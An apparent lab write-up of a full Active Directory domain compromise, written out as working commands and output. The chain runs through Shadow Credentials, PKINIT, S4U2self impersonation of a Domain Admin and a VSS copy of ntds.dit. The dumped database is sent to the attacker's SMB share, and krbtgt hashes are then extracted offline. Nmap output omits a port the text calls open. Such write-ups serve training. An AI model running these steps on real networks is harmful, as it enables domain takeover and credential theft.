### Millennium (Medium) — Active Directory Lab Writeup

    Target: 10.1.12.248 — DC01.MILLENNIUM.CORP (Windows Server 2022, Domain Controller)
    Domain: MILLENNIUM.CORP
    Initial creds: MILLENNIUM.CORP\tester : Pencil Testers
    Scenario: Assumed breach, hardened firewall — SMB (445) and LDAP (389/636) filtered. Alternative attack surfaces required.
    Objective: Full domain compromise, proven via krbtgt extraction.

### 1. Reconnaissance
    nmap -sCV 10.1.12.248

### Result 

    PORT     STATE SERVICE       VERSION
    53/tcp   open  domain        Simple DNS Plus
    88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
    135/tcp  open  msrpc         Microsoft Windows RPC
    139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
    464/tcp  open  kpasswd5?
    593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP
    3268/tcp open  ldap          Microsoft Windows AD LDAP (Domain: MILLENNIUM.CORP)
    3269/tcp open  ssl/ldap      Microsoft Windows AD LDAP
    3389/tcp open  ms-wbt-server Microsoft Terminal Services
    5985/tcp open  http          Microsoft HTTPAPI httpd 2.0

Key findings:

    9389/tcp (ADWS) is open — this is the intended enumeration path (LDAP on 389/636 filtered, but ADWS is not).

    5985 (WinRM) open — viable landing point.

    RDP (3389) open — alternative landing point.

    SMB 445 filtered — cannot use SMB/LDAP for enumeration.

    SMB signing enabled & required (from host scripts).

Add to /etc/hosts:
    echo "10.1.12.248 DC01.MILLENNIUM.CORP MILLENNIUM.CORP" | sudo tee -a /etc/hosts


### 2. Enumeration over ADWS (Bypassing Filtered LDAP/SMB)
Install SOAPy (note: the binary is case-sensitive: SOAPy):

    pipx install git+https://github.com/logangoins/SOAPy

Enumerate users, groups, computers over ADWS (9389):

    SOAPy 'MILLENNIUM.CORP/tester:Pencil Testers@10.1.12.248' --users --groups --computers

Result:

    [+] ADWS data collection complete: 6 objects saved to .soapy_data
    [+] ADWS data collection complete: 1 objects saved to .soapy_data
    [+] ADWS data collection complete: 48 objects saved to .soapy_data

![alt text](image-26.png)

Dump the collected data for analysis:

    SOAPy --show

![alt text](image-27.png)

Critical findings from the dump:

    Object	Detail
    tester (SID …-1105)	CN=tester,OU=Vendors,OU=Departments — standard domain user, primaryGroupID: 513 (Domain Users)
    Sully (SID …-1107)	CN=Sully,OU=ITOps,OU=Departments — "Junior System Admin"
    ATHENA (SID …-1106)	CN=ATHENA,OU=ITOps — member of Domain Admins — "Tier0 Account for domain administration"
    DC01 (DC01$)	CN=DC01,OU=Domain Controllers — the DC machine account
    Domain Users	primaryGroupID 513 — this group has GenericAll over sully (visible in ACL / nTSecurityDescriptor)

The intended ACL chain (confirmed via BloodHound/BOFHound visualization of the SOAPy data):

    tester --(member of)--> Domain Users --(GenericAll)--> sully --(GenericWrite)--> DC01$ --(S4U2self)--> ATHENA (Domain Admin)

*Why this matters: Because tester is in Domain Users, and Domain Users has GenericAll on sully, tester can write to sully's msDS-KeyCredentialLink → Shadow Credentials attack. Then sully's GenericWrite on DC01$ allows the same against the DC machine account → S4U2self → impersonate ATHENA.*

### 3. Shadow Credentials on sully (as tester)
Use SOAPy to add a Shadow Credential to sully:

    SOAPy 'MILLENNIUM.CORP/tester:Pencil Testers@10.1.12.248' --shadow-creds add --shadow-target sully

Result:

    [+] Target found: CN=Sully,OU=ITOps,OU=Departments,DC=MILLENNIUM,DC=CORP
    [+] Certificate generated
    [+] KeyCredential generated with DeviceID: 034438fc-1074-023c-412a-669507e5896c
    [+] Successfully updated msDS-KeyCredentialLink
    [*] No filename provided, using: 9zXQPivm
    [*] No password provided, using: SQ4V6W0HgiO9pWFMAkpZ
    [+] Saved PFX certificate: 9zXQPivm.pfx
    [+] PFX password: SQ4V6W0HgiO9pWFMAkpZ

![alt text](image-28.png)

Obtained:

- PFX: 9zXQPivm.pfx
- Password: SQ4V6W0HgiO9pWFMAkpZ

### 4. Authenticate as sully (PKINIT) with Certipy

    certipy-ad auth -pfx 9zXQPivm.pfx -password 'SQ4V6W0HgiO9pWFMAkpZ' \
    -dc-ip 10.1.12.248 -domain MILLENNIUM.CORP -username sully

Result:

    [*] Using principal: 'sully@millennium.corp'
    [*] Trying to get TGT...
    [*] Got TGT
    [*] Saving credential cache to 'sully.ccache'
    [*] Wrote credential cache to 'sully.ccache'
    [*] Trying to retrieve NT hash for 'sully'
    [*] Got hash for 'sully@millennium.corp': aad3b435b51404eeaad3b435b51404ee:7824282ac1df535de6726dac2b68556e

![alt text](image-29.png)

Obtained:

- sully.ccache (TGT)
- sully NT hash: 7824282ac1df535de6726dac2b68556e

*The No identities found in this certificate warning is non-fatal — the TGT was issued successfully because PKINIT validation of the msDS-KeyCredentialLink succeeded.*

### 5. Shadow Credentials on DC01$ (as sully)
sully has GenericWrite over DC01$. Add a Shadow Credential to the DC machine account using sully's TGT:

    export KRB5CCNAME=sully.ccache
    SOAPy 'MILLENNIUM.CORP/sully@DC01.MILLENNIUM.CORP' -k --shadow-creds add --shadow-target 'DC01$'

    [+] Target found: CN=DC01,OU=Domain Controllers,DC=MILLENNIUM,DC=CORP
    [+] Certificate generated
    [+] KeyCredential generated with DeviceID: c873be86-ed9e-0c70-7d90-adc18f4bed65
    [+] Successfully updated msDS-KeyCredentialLink
    [*] No filename provided, using: 7ZN5kkrk
    [*] No password provided, using: IY9YVxAnwlWvGXY512vg
    [+] Saved PFX certificate: 7ZN5kkrk.pfx
    [+] PFX password: IY9YVxAnwlWvGXY512vg

Obtained:
- PFX: 7ZN5kkrk.pfx
- Password: IY9YVxAnwlWvGXY512vg

### 6. Authenticate as DC01$ (PKINIT)

    certipy-ad auth -pfx 7ZN5kkrk.pfx -password 'IY9YVxAnwlWvGXY512vg' \
    -dc-ip 10.1.12.248 -domain MILLENNIUM.CORP -username 'DC01$'

![alt text](image-30.png)

Obtained:
- dc01.ccache (DC machine TGT)
- DC01$ NT hash: 5036dfe85d2b0e472d110f5d25de71df

### 7. S4U2self — Impersonate ATHENA (Domain Admin)
The DC machine account (DC01$) can delegate to itself. Use impacket-getST with -self (S4U2self only) and -altservice to rewrite the service class to HTTP for WinRM:

    export KRB5CCNAME=dc01.ccache
    impacket-getST -spn HTTP/DC01.MILLENNIUM.CORP \
    -impersonate athena \
    -dc-ip 10.1.12.248 \
    -k -no-pass \
    -self \
    -altservice HTTP/DC01.MILLENNIUM.CORP \
    'MILLENNIUM.CORP/DC01$'

![alt text](image-32.png)

Obtained: athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache

*Note: -spn is ignored in -self mode (S4U2self has no SPN param); the ticket's service class is rewritten via -altservice, which is what makes it usable for WinRM (HTTP/).*

### 8. WinRM as ATHENA (Domain Admin)

    export KRB5CCNAME='athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache'
    evil-winrm -i DC01.MILLENNIUM.CORP -r MILLENNIUM.CORP \
    -K 'athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache'

Result:

    Info: Establishing connection to remote endpoint
    Info: Connection successful
    *Evil-WinRM* PS C:\Users\ATHENA\Documents>

![alt text](image-33.png)

Confirm privilege:

    whoami /all

Result:

    User Name         SID
    millennium\athena S-1-5-21-1691246242-3114514786-1121500304-1106

    Group Name                                        ...
    MILLENNIUM\Domain Admins                          Group   S-1-5-21-...-512
    BUILTIN\Administrators                            Alias   S-1-5-32-544
    ...
    PRIVILEGES:
    SeDebugPrivilege, SeBackupPrivilege, SeRestorePrivilege, SeTakeOwnershipPrivilege,
    SeLoadDriverPrivilege, SeImpersonatePrivilege, SeEnableDelegationPrivilege, etc.
    Mandatory Label\High Mandatory Level

**Escalation achieved: MILLENNIUM\athena is a Domain Admin with full admin rights on the DC.**

### 9. Post-Compromise — Dump NTDS
#### 9a. Attempt DCSync

    export KRB5CCNAME='athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache'
    impacket-secretsdump -k -no-pass -just-dc-user krbtgt 'MILLENNIUM.CORP/athena@DC01.MILLENNIUM.CORP'

Result:

    [-] 'NoneType' object has no attribute 'getRemoteHost'
    [*] Something went wrong with the DRSUAPI approach. Try again with -use-vss parameter

DCSync failed (DRSUAPI parsing issue). Fallback: use SeBackupPrivilege to extract ntds.dit via VSS.

#### 9b. VSS Shadow Copy + Extract NTDS.dit
Create the diskshadow script (metadata CAB path must be explicit to avoid "read-only working directory" error):

    "set metadata C:\Windows\Temp\meta.cab`r`nset context persistent nowriters`r`nadd volume c: alias mybackup`r`ncreate`r`nexpose %mybackup% z:" | Out-File -Encoding ascii C:\Windows\Temp\shadow.dsh
    diskshadow /s C:\Windows\Temp\shadow.dsh

![alt text](image-34.png)

Copy ntds.dit using Backup mode (leverages SeBackupPrivilege):

    cd C:\Windows\Temp
    robocopy /b Z:\Windows\NTDS . ntds.dit

Result:
               Total    Copied   Skipped  Mismatch    FAILED    Extras
    Files :         1         1         0         0         0         0
    Bytes :   16.00 m   16.00 m         0         0         0         0
   Ended : ... 8:51:47 AM

Save the SYSTEM hive (needed for offline decryption):

    reg save hklm\system C:\Windows\Temp\SYSTEM

#### 9c. Exfiltrate (evil-winrm download crashed — used SMB instead)
evil-winrm's file manager threw a Ruby error (uninitialized constant WinRM::FS::FileManager::EstandardError). Switched to SMB exfil to the Kali tun0 IP (10.200.132.179), not the DC IP:

    impacket-smbserver share /home/kali/Downloads -smb2support -username x -password x

DC (WinRM):

    net use \\10.200.132.179\share /user:x x
    copy C:\Windows\Temp\ntds.dit \\10.200.132.179\share\ntds.dit
    copy C:\Windows\Temp\SYSTEM   \\10.200.132.179\share\SYSTEM

![alt text](image-35.png)

### 10. Offline Hash Extraction (Final Proof)

    impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL


![alt text](image-37.png)

Found KRBTGT NT HASH!!!


